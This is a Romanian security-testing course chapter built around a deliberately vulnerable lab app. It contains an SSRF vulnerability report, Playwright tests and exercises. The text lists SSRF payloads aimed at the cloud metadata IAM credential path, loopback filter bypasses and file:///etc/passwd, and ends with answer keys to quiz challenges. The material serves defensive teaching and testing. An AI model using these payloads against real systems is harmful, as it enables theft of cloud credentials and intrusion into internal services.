- **Ca admin, în vulnerabil:** trei cereri sunt suficiente pentru drumul complet al unui atacator: lista categoriilor de metadata (`iam/` apare în listă), numele rolului (`finpulse-ec2-role`) și **credențialele temporare** ale rolului (`AccessKeyId`, `SecretAccessKey`, `Token`, `Expiration`), toate false în laborator. Cu credențiale reale, atacatorul ar putea apela API-urile cloud cu permisiunile serverului.
- **Ca admin, în securizat:** `400 Destination not allowed` pentru toate trei. Faptul că ruta este rezervată administratorilor **nu** este o protecție suficientă: un cont de administrator compromis sau un administrator rău-intenționat nu trebuie să poată citi credențialele infrastructurii.
- **Ca analist (Alice):** `403 Insufficient permissions` în ambele moduri: controlul de rol este corect. Previzualizarea link-urilor, deschisă oricărui utilizator, rămâne însă calea mai gravă (secțiunea 7.3).
:::

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-704 – SSRF în `GET /api/v1/link-preview`: orice utilizator autentificat citește serviciile interne și credențialele IAM din serviciul de metadata**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A10:2021 / A01:2025 Broken Access Control · API7:2023 Server Side Request Forgery · CWE-918 · WSTG-INPV-19 · ASVS 5.0 V1/V15 |
| Severitate | **8.4 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:H/SI:H/SA:N` |
| Prioritate propusă | P1 – compromiterea credențialelor infrastructurii cloud de către orice client |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` (metadata simulată de laborator) |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test, rol analyst) |

**Pași de reproducere:**

1. Autentifică-te ca Alice.
2. `GET /api/v1/link-preview?url=http://127.0.0.1:3000/__lab/info` → `200`, `bodySnippet` conține răspunsul rutei interne.
3. `GET /api/v1/link-preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role` → `200`, `bodySnippet` conține `AccessKeyId`, `SecretAccessKey`, `Token`.
4. Variante care ocolesc un filtru pe text: `http://2130706433/…`, `http://[::ffff:127.0.0.1]/…`, `http://localtest.me/…`, redirect `302` de pe un host public.

**Rezultat așteptat:** `400 {"error":"ssrf_blocked","message":"Destination not allowed"}` pentru orice destinație care se rezolvă pe o adresă non-publică, pentru scheme non-HTTP(S) și pentru credențiale în URL; redirect-urile nu sunt urmate.

**Rezultat obținut:** toate destinațiile interne sunt accesate, inclusiv după redirect (transcrierile `s7_07_ssrf_link_preview` și `s7_08_ssrf_webhook_metadata`; testele *link preview blocks …*, *webhook test cannot reach the metadata service* și *redirects are not followed to internal targets*, eșuate în proiectul `vulnerable`).

**Impact:** confidențialitate ridicată pe sistemul vulnerabil (rute și servicii interne) și impact ridicat pe **sistemele ulterioare** (`SC:H/SI:H`): credențialele rolului dau acces de citire și scriere la resursele cloud ale aplicației (stocare, cozi, baze de date), în limita permisiunilor rolului.

**Recomandare de remediere:** (1) allowlist de scheme (`http`, `https`) și refuzarea credențialelor în URL; (2) rezolvarea numelui și blocarea oricărei adrese non-publice (loopback, `0/8`, `10/8`, `172.16/12`, `192.168/16`, `100.64/10`, `169.254/16`, multicast, `::1`, `fc00::/7`, `fe80::/10`, IPv4 mapat în IPv6), apoi conectarea **la IP-ul verificat** (împotriva DNS rebinding); (3) redirect-urile dezactivate sau reverificate la fiecare pas; (4) pe infrastructură: IMDSv2 obligatoriu, rol cu permisiuni minime, egress firewall pentru serviciul care face cererile; (5) pentru webhook-uri, ideal un allowlist de domenii înregistrate de client și verificate.

**Retest:** în `FINPULSE_MODE=secure`, toate payload-urile din tabelul 7.4 primesc `400 ssrf_blocked`, `https://example.com/` funcționează, redirect-ul este întors ca `302` fără conținut intern → **remediat (verificat)**.
:::

### 7.6 Validarea corectă a unei destinații

![Fig. 13 — Validarea unei destinații SSRF, pas cu pas](/images/sessions/security-testing-owasp/sec_s7/fig13_url_validation.png)
<span class="image-caption">**Fig. 13** — Validarea unei destinații SSRF, pas cu pas:</span>

- **Parsează** URL-ul cu parserul standard (WHATWG `new URL()`), nu cu expresii regulate. Parserul normalizează scrierile alternative (`2130706433` → `127.0.0.1`).
- **Schema** trebuie să fie `http` sau `https`; **fără** `user:pass@`.
- **Rezolvă** numele o singură dată și **clasifică** fiecare IP rezultat: orice adresă non-publică înseamnă refuz.
- **Conectează-te la IP-ul verificat**, nu rezolva din nou numele: altfel un atacator care controlează DNS-ul poate răspunde „public” la verificare și „127.0.0.1” la conectare (**DNS rebinding**, încă un TOCTOU, Capitolul 6).
- **Nu urma redirect-urile** automat; dacă trebuie urmate, reia validarea pentru fiecare `Location`.
- **Limitează** dimensiunea răspunsului, durata cererii și ce întorci clientului (un titlu și un rezumat, nu răspunsul brut).
- **Concluzia:** FinPulse securizat implementează exact acest lanț în `checkDestination()` și `fetchSecure()`. Testele tale de retest trebuie să lovească fiecare verigă: schemă, scriere alternativă, nume DNS, redirect.

::: warning 🕵️ Ochiul de Tester: Caută parametrii-URL și în locurile „plictisitoare”
SSRF-urile cele mai grave sunt rareori în câmpul numit `url`. Caută în OpenAPI și în traficul capturat orice câmp care arată a URL, host sau cale: `callbackUrl`, `webhook`, `redirect_uri`, `imageUrl`, `avatar`, `feed`, `import`, `logoUrl`, `pdfTemplate`, header-e precum `X-Forwarded-Host` sau `Host` folosite pentru link-uri, fișiere SVG sau XML care pot referi resurse externe, documente Office încărcate și convertite pe server. Pentru *blind SSRF* (răspunsul nu se întoarce), pe laborator folosești diferențele de cod și de timp; pe staging, cu acordul echipei, un server de colectare propriu (de exemplu o instanță internă ca OWASP ZAP callback sau un endpoint al echipei de QA), niciodată servicii publice de colectare cu date de client.
:::

## Capitolul 8: Matricea de testare, suita Playwright și co-pilotul AI ⚙️

::: info 🧠 Perspectivă
Ai acum patru rapoarte și opt laboratoare. Ultimul pas al unei sesiuni de testare de securitate este să transformi ce ai găsit în ceva **repetabil**: o matrice pe care o poate rula oricine din echipă, teste automate care rulează la fiecare commit și o listă de întrebări pentru următoarea funcționalitate. În Sesiunea 8 vei lega toate acestea într-un pipeline de CI cu porți de securitate; aici pregătești piesele pentru A02, A04 și A10.
:::

### 8.1 Matricea de testare a sesiunii (WSTG)

| # | Verificare | WSTG / API Top 10 | Rezultat așteptat (securizat) | Vulnerabil | Unde |
|---|---|---|---|---|---|
| 1 | Algoritmul de stocare a parolelor | WSTG-CRYP-04 | Argon2id/bcrypt/scrypt/PBKDF2 cu salt unic | MD5 fără salt | 2.4 |
| 2 | Hash-uri sau secrete în răspunsuri | WSTG-INFO-05 · API3 | niciun `passwordHash`, `apiKey`, token | prezente | 3.3 |
| 3 | DTO minimal pe profil | API3 | `id`, `displayName`, `role` | 13 câmpuri | 3.3 |
| 4 | Utilizator din alt tenant | WSTG-ATHZ-04 · API1 | `404` | `200` | 3.3 |
| 5 | Cheie API în query string | WSTG-CRYP-03 | `400` cu mesaj explicit | acceptată | 4.2 |
| 6 | Mascarea secretelor în log-uri | ASVS V16 | `api_key=***` | cheia în clar | 4.2 |
| 7 | Preț și total trimise de client | WSTG-BUSL-01/02 | prețul din catalog | prețul clientului | 5.2 |
| 8 | Cantitate 0 / negativă / fracționară | WSTG-BUSL-01 | `400` | acceptată | 5.2 |
| 9 | Plata fără aprobare | WSTG-BUSL-06 | `409 invalid_state` | `200 paid` | 5.3 |
| 10 | Plata comenzii altui tenant | WSTG-ATHZ-04 | `404` | `200 paid` | 5.3 |
| 11 | Retrageri simultane | WSTG-BUSL-04 | un `200`, restul `409`, sold ≥ 0 | sold negativ | 6.3 |
| 12 | Cupon aplicat simultan | WSTG-BUSL-05 | o singură aplicare | aplicări multiple | 6.3 |
| 13 | Retry cu `Idempotency-Key` | WSTG-BUSL-04 | același răspuns, o singură execuție | execuție dublă | 6.3 |
| 14 | SSRF loopback, scrieri alternative, DNS | WSTG-INPV-19 · API7 | `400 ssrf_blocked` | conținut intern | 7.3 |
| 15 | SSRF metadata cloud și redirect | WSTG-INPV-19 · API7 | `400`; redirect neurmat | credențiale IAM | 7.3, 7.5 |

![Fig. 14 — Matricea S7 rulată pe ambele moduri ale laboratorului](/images/sessions/security-testing-owasp/sec_s7/fig14_s7_matrix_heatmap.png)
<span class="image-caption">**Fig. 14** — Matricea S7 rulată pe ambele moduri ale laboratorului:</span>

- Fiecare rând este o verificare din tabelul de mai sus, grupată pe categoria OWASP (A02, A04, A10, plus A01 pentru cele două verificări cross-tenant).
- Coloana **vulnerabil** este aproape în întregime roșie: laboratorul a fost construit să conțină fiecare problemă. Coloana **securizat** este verde: remedierile din cod trec toate verificările.
- Singurele verificări verzi în ambele moduri sunt cele în care controlul exista deja în vulnerabil (de exemplu `403` la aprobarea ca analist, testul pozitiv `example.com`). Ele sunt la fel de importante: dovedesc că testul nu „pică orice”.
- **Concluzia:** o matrice bună are și rânduri care trebuie să **treacă** în ambele moduri. Fără ele nu poți distinge o remediere corectă de un endpoint care refuză totul.

### 8.2 Suita Playwright a sesiunii

Fișierul `security-tests/tests/s7/crypto-logic-ssrf.spec.ts` din depozitul laboratorului acoperă toată matricea, în trei grupuri (`S7 · PII & crypto`, `S7 · business logic & race conditions`, `S7 · SSRF`). Un exemplu din grupul SSRF: aceeași aserțiune, aplicată pe o listă de payload-uri, ca un test parametrizat.

```typescript
const blocked = [
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role',
  'http://127.0.0.1:3000/__lab/info',
  'http://localhost/__lab/info',
  'http://2130706433/__lab/info',
  'http://[::ffff:127.0.0.1]/__lab/info',
  'http://localtest.me/__lab/info',
  'http://169.254.169.254.nip.io/latest/meta-data/',
  'http://10.0.0.5/',
  'file:///etc/passwd',
];
for (const url of blocked) {
  test(`link preview blocks ${url}`, async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A10 SSRF');
    const r = await request.get(`/api/v1/link-preview?url=${encodeURIComponent(url)}`, { headers: await lab.as(USERS.alice) });
    expect(r.status()).toBe(400);
    expect(await r.json()).toEqual({ error: 'ssrf_blocked', message: 'Destination not allowed' });
  });
}
```

Rularea, din folderul `security-tests` al depozitului:

```bash
npx playwright test tests/s7 --project=secure       # toate verzi: remedierile funcționează
npx playwright test tests/s7 --project=vulnerable   # finding-urile apar ca „expected to fail”
npx playwright show-report                          # raportul HTML, cu trace-uri la eșecuri
```

- Lista `blocked` conține categoriile din tabelul 7.4: metadata (direct și prin `nip.io`), loopback în mai multe scrieri (`127.0.0.1`, zecimal, IPv6 mapat), nume DNS spre loopback (`localhost`, `localtest.me`), rețea privată și `file://`. Când găsești o ocolire nouă, adaugi o linie, nu un test nou.
- Fiecare test începe cu `lab.reset()` (în `beforeEach`), deci testele de cursă și de comenzi nu se influențează între ele. Configurația rulează cu `workers: 1`, pentru că toate testele folosesc aceeași instanță a laboratorului.
- Testele care trebuie să treacă în **ambele** moduri (testul pozitiv `example.com`, cuponul expirat, cheia în header) nu au `knownVulnerability()`.

### 8.3 Co-pilotul AI pentru invarianți și abuse cases

Logica de business este zona în care un asistent AI ajută cel mai mult la **brainstorming** și cel mai puțin la **verdict**: nu cunoaște regulile tale, dar cunoaște tiparele de abuz din mii de aplicații.

::: info 🤖 Co-pilot AI – prompt + guardrails
```text
Rol: ești un tester de securitate senior specializat în logică de business și condiții de cursă.
Context: aplicație SaaS multi-tenant de finanțe (comenzi cu aprobare, portofel cu sold, cupoane, webhook-uri).
Fluxul de mai jos este descris în pași, cu rutele HTTP reale; rolurile sunt viewer < analyst < admin.
Sarcină:
1. Scrie invarianții de business ai fluxului (reguli care trebuie să fie mereu adevărate).
2. Pentru fiecare invariant, dă 2–3 abuse cases concrete: ce cerere trimit, în ce stare, cu ce rol,
   inclusiv variante cu cereri simultane (maximum 5) și cu reluarea aceleiași cereri.
3. Pentru fiecare abuse case: rezultatul SECURIZAT așteptat (status HTTP + corp de eroare) și
   categoria OWASP Top 10 2021 + 2025 + WSTG-BUSL.
4. Marchează explicit ce presupuneri ai făcut despre reguli care nu sunt în descriere.
Nu inventa rute: folosește doar lista de mai jos. Format: tabel Markdown.
<DESCRIEREA FLUXULUI + LISTA DE RUTE, FĂRĂ DATE REALE>
```

**Guardrails:**

- Fără date reale: nici solduri, nici IBAN-uri, nici token-uri. Descrii fluxul, nu copiezi trafic de producție.
- Invarianții propuși de AI se **validează cu Product Owner-ul**: modelul poate inventa reguli plauzibile („rambursarea maximă este 30 de zile”) care nu există în produsul tău.
- Nu cere AI-ului scripturi care trimit sute de cereri „ca să fie sigur că prinde cursa”: limita de concurență din laborator (cel mult 10) se aplică și codului generat.
- Codul de test generat (Playwright, curl) se rulează întâi pe laborator și se citește linie cu linie: verifică mai ales că trimite cererile **în paralel** (`Promise.all`), nu secvențial (`for … await`), altfel testul de cursă trece fals.
:::

### 8.4 Fișă de recapitulare

![Fig. 15 — Cele patru rapoarte ale sesiunii: severitatea CVSS 4.0 și prioritatea propusă](/images/sessions/security-testing-owasp/sec_s7/fig15_s7_findings_cvss.png)
<span class="image-caption">**Fig. 15** — Cele patru rapoarte ale sesiunii: severitatea CVSS 4.0 și prioritatea propusă:</span>

- Trei rapoarte sunt **High** (8.6, 8.4, 7.1), iar condiția de cursă este **Medium** (6.0) din cauza `AT:P`.
- Toate patru au prioritatea **P1**: fiecare duce la pierdere financiară directă sau la compromiterea datelor tuturor clienților.
- **Concluzia:** scorul CVSS descrie severitatea tehnică; prioritatea ține de business. Le raportezi pe amândouă, separat și argumentat.

| Temă | Regula de aur | Testul minim |
|---|---|---|
| Codare / hash / criptare | parolele se hash-uiesc lent, cu salt; datele recuperabile se criptează; codarea nu protejează | identifici formatul hash-ului |
| Stocarea parolelor | Argon2id (19 MiB, t=2, p=1) / scrypt / bcrypt ≥ 10 / PBKDF2 ≥ 600 000 | două conturi, aceeași parolă, hash-uri diferite |
| PII și over-fetching | DTO cu allowlist; fiecare câmp justificat de un ecran | răspunsul brut vs. ce afișează UI-ul |
| Secrete în URL și log-uri | secretele doar în header-e sau în corp; log-uri mascate | cheia în query string → `400`; „canari” căutați în log-uri |
| Preț și cantitate | serverul calculează; clientul trimite doar `sku` + `quantity` | `unitPrice: 0.01`, cantități 0 / -3 / 1.5 |
| Mașini de stări | fiecare tranziție verifică starea și actorul | `pay` din `submitted` → `409` |
| Condiții de cursă | verificare + scriere atomice; `Idempotency-Key` pentru retry | 5 cereri simultane, cel mult un succes, sold ≥ 0 |
| SSRF | allowlist de scheme, IP rezolvat verificat, fără redirect-uri, metadata protejată | loopback în 4 scrieri, metadata, redirect, `file://` |

## Laboratoare Interactive FinPulse (în Browser) 🛡️

::: tip ⚡ Practică Instant (fără Docker necesar)
Verifică mascarea câmpurilor sensibile în DTO, validarea sumelor de transfer pe server și filtrarea allowlist a webhook-urilor direct în browser în modurile **Vulnerabil (`:3000`)** și **Securizat (`:3001`)**.
:::

<SecurityLab id="sec-lab-s7-pii" />

<SecurityLab id="sec-lab-s7-logic" />

<SecurityLab id="sec-lab-s7-ssrf" />

## Capitolul 9: Provocări interactive și misiunea practică 🎮

::: info 🧠 Perspectivă
Capitolul are **15 provocări**: exact cele de pe pagina Sesiunii 7 din LMS-ul QualiAdept (componenta `<InteractiveChallenge>`), în ordine progresivă, de la ★☆☆ Ușor la ★★☆ Mediu și ★★★ Avansat. La fiecare sunt notate tipul, eticheta OWASP și capitolul din suport la care se referă. În LMS alegi răspunsul, apeși **Verifică** și primești explicația; progresul tău se salvează după **ID-ul** provocării. Răspunsurile și explicațiile sunt în Anexă: încearcă fiecare provocare înainte să le citești.
:::

> 💡 Știai că? Majoritatea provocărilor au un distractor plauzibil, construit după greșelile pe care le fac cel mai des testerii la început. Dacă ai greșit, întoarce-te la capitolul indicat înainte de o nouă încercare: insigna „Rezolvat” arată că ai bifat provocarea, nu că ai înțeles-o.

### 9.1 Parola „criptată” din export

<InteractiveChallenge id="sec-s7-8" />

### 9.2 Auditul stocării parolelor în baza de date de staging

<InteractiveChallenge id="sec-s7-1" />

### 9.3 Testarea Race Conditions (Double-Spend) pe un Voucher / Transfer

<InteractiveChallenge id="sec-s7-2" />

### 9.4 Identifică payload-ul de testare SSRF (Server-Side Request Forgery)

<InteractiveChallenge id="sec-s7-3" />

### 9.5 Ce câmp nu avea voie să plece de pe server?

<InteractiveChallenge id="sec-s7-4" />

### 9.6 Cheia API din query string

<InteractiveChallenge id="sec-s7-15" />

### 9.7 Ce nu are voie să apară niciodată în log?

<InteractiveChallenge id="sec-s7-11" />

### 9.8 Id-ul WSTG pentru plata fără aprobare

<InteractiveChallenge id="sec-s7-9" />

### 9.9 Plată fără aprobare: care e remedierea?

<InteractiveChallenge id="sec-s7-6" />

### 9.10 Testul de double-spend pe portofel, în ordine

<InteractiveChallenge id="sec-s7-5" />

### 9.11 Ce cereri testează invarianții I1 și I2?

<InteractiveChallenge id="sec-s7-12" />

### 9.12 Unde se deschide fereastra cursei?

<InteractiveChallenge id="sec-s7-14" />

### 9.13 Payload-uri SSRF pentru blocklist-ul webhook-ului

<InteractiveChallenge id="sec-s7-7" />

### 9.14 `127.0.0.1` scris ca un singur număr

<InteractiveChallenge id="sec-s7-10" />

### 9.15 Validarea corectă a unei destinații SSRF, în ordine

<InteractiveChallenge id="sec-s7-13" />

### 9.16 Misiunea practică: „Auditul financiar” al release candidate-ului FinPulse

**Context.** Echipa FinPulse pregătește release-ul 1.1 cu remedierile pentru FP-SEC-701…704. Product Owner-ul îți cere „încă o trecere” pe zonele cu bani și date personale, cu teste automate pe care le poate rula oricine din echipă.

**Ce ai de făcut:**

1. Scrie fișierul `security-tests/tests/s7/mission-ssrf-logic.spec.ts` cu cel puțin **patru grupuri** de teste, toate descriind comportamentul securizat și marcate cu `knownVulnerability()` unde e cazul:
   - **SSRF, scrieri noi:** cel puțin cinci URL-uri care **nu** sunt în lista `blocked` din suita laboratorului (de exemplu hexazecimal, formă scurtă, `0.0.0.0`, IPv6 loopback, metadata după nume, rețea `192.168`, credențiale în URL); fiecare trebuie să primească `400 ssrf_blocked`.
   - **BOLA pe o acțiune:** Alice nu poate plăti comanda `5002` (Org Beta) → `404`.
   - **Cache:** răspunsul `GET /api/v1/users/1001` are `Cache-Control: no-store`.
   - **Precizia sumelor:** o retragere de `10.005` primește `400`, iar soldul rămâne `100`.
2. Rulează testele în ambele proiecte (`--project=secure`, `--project=vulnerable`) și salvează raportul HTML.
3. Pentru **unul** dintre finding-urile găsite în proiectul `vulnerable`, scrie un raport QualiAdept complet (titlu, clasificare, vector CVSS 4.0 calculat în calculatorul FIRST, pași, rezultat așteptat/obținut, impact, remediere, retest).
4. Adaugă două rânduri noi în matricea din 8.1, pentru verificările pe care le-ai introdus.

**Criterii de acceptanță:**

- în proiectul `secure`, **toate** testele tale trec; în proiectul `vulnerable`, toate testele cu `knownVulnerability()` apar ca *expected to fail* (niciunul *unexpectedly passed*);
- niciun test nu trimite mai mult de 5 cereri simultane și niciunul nu iese din laborator (toate URL-urile SSRF sunt rezolvate de rezolvitorul fals al FinPulse);
- raportul are vectorul CVSS 4.0 complet și scorul copiat din calculatorul FIRST, cu justificarea fiecărei metrici;
- testele sunt independente (fiecare pornește de la `lab.reset()`).

**Bonus:** extinde testul de cursă al suitei la cupoane cu **două conturi** diferite (Alice și Vera, același cupon, în paralel): fiecare trebuie să-l poată aplica o singură dată. Ce invariant verifici, de fapt?

## Capitolul Bonus: Trei incidente reale despre date, bani și cereri falsificate 📰

### B.1 Adobe (2013): parole „criptate”, dar cu indiciile alături

În octombrie 2013, Adobe a anunțat un incident de securitate: atacatorii obținuseră date de cont și informații de plată criptate. Estimarea inițială, de aproximativ 3 milioane de clienți, a crescut la **aproximativ 38 de milioane de conturi active**, iar fișierul publicat ulterior pe Internet conținea în jur de **150 de milioane** de înregistrări. Analiza publicată de Sophos (Naked Security, 4 noiembrie 2013) a arătat de ce dump-ul a fost atât de grav: parolele nu erau hash-uite, ci **criptate reversibil cu 3DES în modul ECB**, cu aceeași cheie pentru toți utilizatorii. În ECB, aceeași parolă produce mereu același text criptat, deci toate conturile cu parola `123456` aveau aceeași valoare. Iar lângă fiecare parolă, în clar, stătea **indiciul** ales de utilizator. Pentru o valoare criptată comună la mii de conturi, indiciile lor („numărul de la 1 la 6”, „parola obișnuită”) dezvăluiau parola fără să fie nevoie de cheie.

**Ce înseamnă pentru tester:** testul „două conturi, aceeași parolă” din Capitolul 2 ar fi găsit problema în cinci minute, iar câmpul „indiciu pentru parolă” este el însuși un finding. Clasificare: A02:2021 / A04:2025, CWE-257 (parole stocate într-un format recuperabil), CWE-327 (algoritm și mod criptografic nepotrivite).

![Foto 6 — Sediul central Adobe din San Jose, California](/images/sessions/security-testing-owasp/photos/sec_s7_adobe.jpg)
<span class="image-caption">**Foto 6** — Sediul central Adobe din San Jose, California (fotografie din 2007). Incidentul din 2013 a devenit exemplul de manual pentru diferența dintre „criptat” și „stocat sigur” în cazul parolelor. Sursa: Coolcaesar, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Adobe_World_Headquarters.jpg).</span>

### B.2 Flexcoin (2014): banca de bitcoin închisă de o condiție de cursă

Flexcoin, o platformă canadiană care se prezenta drept „prima bancă de bitcoin”, a anunțat la începutul lui martie 2014 (atacul avusese loc pe 2 martie) că își închide activitatea după ce un atacator a sustras **896 de bitcoini** (aproximativ 600 000 de dolari la cursul de atunci) din portofelul „fierbinte”. Explicațiile publicate de presa tehnică (Ars Technica, Network World) au descris mecanismul: atacatorul a trimis **simultan** multe cereri de transfer între conturi Flexcoin, înainte ca soldul să fie actualizat, iar sistemul a acceptat transferuri care depășeau soldul real; bitcoinii „creați” astfel au fost apoi retrași. În aceeași săptămână, platforma Poloniex a raportat o pierdere produsă printr-un mecanism asemănător la retrageri. Flexcoin nu a avut resursele necesare să acopere pierderea și s-a închis.

**Ce înseamnă pentru tester:** este exact laboratorul din Capitolul 6, cu bani reali. Cinci cereri paralele și un sold citit de două ori ar fi fost suficiente ca să demonstreze problema pe un mediu de test. Clasificare: A04:2021 / A06:2025, CWE-362, CWE-367, WSTG-BUSL-04.

### B.3 Microsoft Exchange „ProxyLogon” (2021): SSRF ca prim pas spre preluarea serverului

Pe 2 martie 2021, Microsoft a publicat actualizări de urgență pentru Exchange Server on-premises (2013, 2016, 2019), pentru mai multe vulnerabilități deja exploatate. Prima din lanț, **CVE-2021-26855** (numită **ProxyLogon** de cercetătorul care a raportat-o, Orange Tsai de la DEVCORE), era un **SSRF**: componenta proxy a Exchange putea fi convinsă să trimită o cerere arbitrară către serviciile backend, **autentificată ca serverul Exchange însuși**. Combinată cu CVE-2021-27065 (scriere arbitrară de fișiere după autentificare), permitea instalarea de web shell-uri fără nicio parolă. Microsoft a atribuit primele atacuri grupului HAFNIUM, iar după publicare exploatarea a devenit masivă; agenția americană CISA a emis directiva de urgență ED 21-02, cerând agențiilor federale să actualizeze sau să deconecteze serverele.

**Ce înseamnă pentru tester:** SSRF-ul nu înseamnă doar metadata cloud. Orice componentă care tratează cererile „venite de la mine însumi” ca fiind de încredere transformă un SSRF într-o ocolire completă a autentificării. Iar viteza cu care un patch ajunge în producție este o problemă de componente vulnerabile (A06:2021 / A03:2025), tema Sesiunii 8.

::: info 🧪 Exercițiu de reflexie
Alege unul dintre cele trei incidente și scrie, în formatul matricei din 8.1, **trei verificări** care l-ar fi detectat pe un mediu de test înainte de producție: ce cerere, ce rezultat așteptat, ce rezultat ar fi semnalat problema. Care dintre ele poate deveni un test automat în CI și care cere neapărat o persoană?
:::

## Anexa: Soluții și indicații

::: details 🔑 Afișează soluțiile și indicațiile (click pentru a deschide)

### Soluțiile provocărilor interactive (Capitolul 9)

Răspunsurile sunt în ordinea din Capitolul 9. Citește-le doar după ce ai încercat provocarea în LMS.

#### 9.1 Parola „criptată” din export (`sec-s7-8`)

**Variante acceptate:** `Alpha#2026`

**Explicație:** `Alpha#2026` – `QWxwaGEjMjAyNg==` e Base64, adică o CODIFICARE. Oricine o inversează, fără cheie (`echo QWxwaGEjMjAyNg== | base64 -d`). Distincția din 1.1: codificarea schimbă doar forma, hash-ul e unidirecțional (iar pentru parole e lent și cu salt: Argon2id), iar criptarea e reversibilă cu o cheie (pentru date pe care trebuie să le citești din nou, ca IBAN-ul). Parola în clar sau în Base64 înseamnă A02:2021 / A04:2025, CWE-256/CWE-261. Constatarea e Critical indiferent de „eticheta” coloanei, iar exportul în sine e un canal de scurgere PII (3.4).

#### 9.2 Auditul stocării parolelor în baza de date de staging (`sec-s7-1`)

**Răspuns corect:** C) Hash-uri diferite, cu algoritm adaptiv și salt unic (`$argon2id$…`).

**Explicație:** C – corect: Argon2id și bcrypt folosesc un salt unic pentru fiecare utilizator (aceeași parolă dă hash-uri diferite) și un cost de calcul ridicat, care face spargerea offline scumpă (A02:2021, CWE-916, ASVS V11/V6). A – greșit: Base64 e o codare reversibilă, nu criptografie. B – greșit: hash-uri identice înseamnă fără salt, iar MD5/SHA-1 sunt rapide, deci se sparg masiv cu dicționare (Adobe 2013, RockYou). D – greșit: o parolă în clar în browser e accesibilă oricărui XSS și oricui are acces la dispozitiv.

#### 9.3 Testarea Race Conditions (Double-Spend) pe un Voucher / Transfer (`sec-s7-2`)

**Răspuns corect:** A) A04 Insecure Design – race condition (TOCTOU) pe sold.

**Explicație:** A – corect: toate cele 5 cereri citesc soldul „100” înainte ca prima să-l scadă (check-then-act), iar fiecare decide „am fonduri” (CWE-362, A04:2021). Fix: o operație atomică (`UPDATE wallet SET balance = balance - ? WHERE id = ? AND balance >= ?`, cu verificarea numărului de rânduri afectate), `SELECT … FOR UPDATE` sau chei de idempotență. B – greșit: contul e chiar al utilizatorului, deci nu e o problemă de autorizare. C – greșit: cererile sunt noi și simultane, nu reluate după expirarea sesiunii. D – greșit: un rate limit poate reduce fereastra de atac, dar nu elimină cursa. 2 cereri simultane ajung ca s-o declanșeze.

#### 9.4 Identifică payload-ul de testare SSRF (Server-Side Request Forgery) (`sec-s7-3`)

**Răspuns corect:** Linia 2: `{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}`

**Explicație:** Linia 2 testează SSRF spre serviciul intern de metadata cloud (`169.254.169.254`). În lab, acesta e mapat pe un serviciu FALS, local. Un server sigur blochează `localhost`/`127.0.0.0/8`, `::1`, rețelele private (`10/8`, `172.16/12`, `192.168/16`) și `169.254.0.0/16`, DUPĂ rezolvarea DNS, și nu urmează redirect-uri (CWE-918, WSTG-INPV-19). Liniile 1, 3 și 4 sunt URL-uri externe obișnuite, utile doar ca test pozitiv de funcționalitate. Notă: în OWASP Top 10:2025, SSRF (A10:2021) a fost inclus în A01:2025 Broken Access Control.

#### 9.5 Ce câmp nu avea voie să plece de pe server? (`sec-s7-4`)

**Răspuns corect:** Linia 6: `"passwordHash": "bda3b026749ad92d716dc09e775a8369",`

**Explicație:** Linia 6: hash-ul are 32 de caractere hex și niciun prefix, deci e MD5 fără salt. E chiar MD5-ul parolei de lab `Alpha#2026`. MD5-ul se sparge rapid cu dicționare, iar câmpul nu are ce căuta în răspuns: e over-fetching (API3:2023 Excessive Data Exposure, CWE-213) plus stocare slabă a parolelor (A02:2021, CWE-916). Fix din FinPulse SECURE: un DTO de răspuns doar cu `id`, `displayName`, `role` și parole stocate cu Argon2id/bcrypt (verificabil în lab prin `GET /api/v1/admin/password-audit`). Celelalte linii sunt câmpuri de profil legitime pentru propriul cont. Răspunsul complet mai conține `cnp` și `apiKey` (tot over-fetching), iar `GET /api/v1/users/2001` întoarce și utilizatorul din Org Beta (BOLA, S4).

#### 9.6 Cheia API din query string (`sec-s7-15`)

**Răspuns corect:** B) Cheia doar în header-ul `X-API-Key`, `?api_key=` respins, log-uri mascate, cheia rotită.

**Explicație:** B – corect (4.2): un URL ajunge în istoricul browserului, în `Referer` spre alte site-uri, în log-urile de proxy și CDN și în log-ul de acces al aplicației (CWE-598, CWE-532). Secretul se trimite în header, URL-ul cu cheie e refuzat explicit, log-urile maschează, iar cheia deja expusă se rotește. A – greșit: TLS protejează transportul, dar URL-ul complet e scris în clar la ambele capete (log-uri, istoric). C – greșit: Base64 e codificare, nu protecție. D – greșit: problema e locul cheii, nu metoda. E – greșit: o cheie mai scurtă e mai slabă și rămâne tot în log.

#### 9.7 Ce nu are voie să apară niciodată în log? (`sec-s7-11`)

**Răspuns corect:** A + C + E

**Explicație:** A, C, E – nu au voie să apară. A: o parolă greșită e adesea parola corectă cu o greșeală de tastare. C: token-urile și cheile din log devin acces pentru oricine citește log-ul (laboratorul din 4.2: în modul vulnerabil, `GET /__lab/logs/access` arată `api_key` în clar, iar în secure arată `api_key=***`). E: PII complet, CWE-532. B – trebuie să apară: evenimentul de autentificare cu utilizator, IP și oră e exact ce cere A09. D – trebuie să apară: refuzurile de autorizare și erorile cu `correlationId` permit investigarea. Auditul are două direcții: evenimentul EXISTĂ? Log-ul e CURAT (`grep` după canari)?

#### 9.8 Id-ul WSTG pentru plata fără aprobare (`sec-s7-9`)

**Variante acceptate:** `WSTG-BUSL-06`, `BUSL-06`, `WSTG-BUSL-6`, `WSTG BUSL 06`

**Explicație:** WSTG-BUSL-06 – Testing for the Circumvention of Work Flows. Celelalte din 5.1: `BUSL-01` validarea datelor de business (prețul din catalog, I1), `BUSL-02` cereri falsificate, `BUSL-04` timpul procesului (cursele I6/I8), `BUSL-05` limita de utilizări ale unei funcții (cuponul o singură dată), `BUSL-08/09` upload (S6). În modul secure răspunsul așteptat e `409 {"error":"invalid_state","message":"Cannot pay an order in state submitted"}`. Clasificare: A04:2021 / A06:2025 Insecure Design.

#### 9.9 Plată fără aprobare: care e remedierea? (`sec-s7-6`)

**Răspuns corect:** A) Serverul impune tranzițiile permise și răspunde `409 invalid_state`.

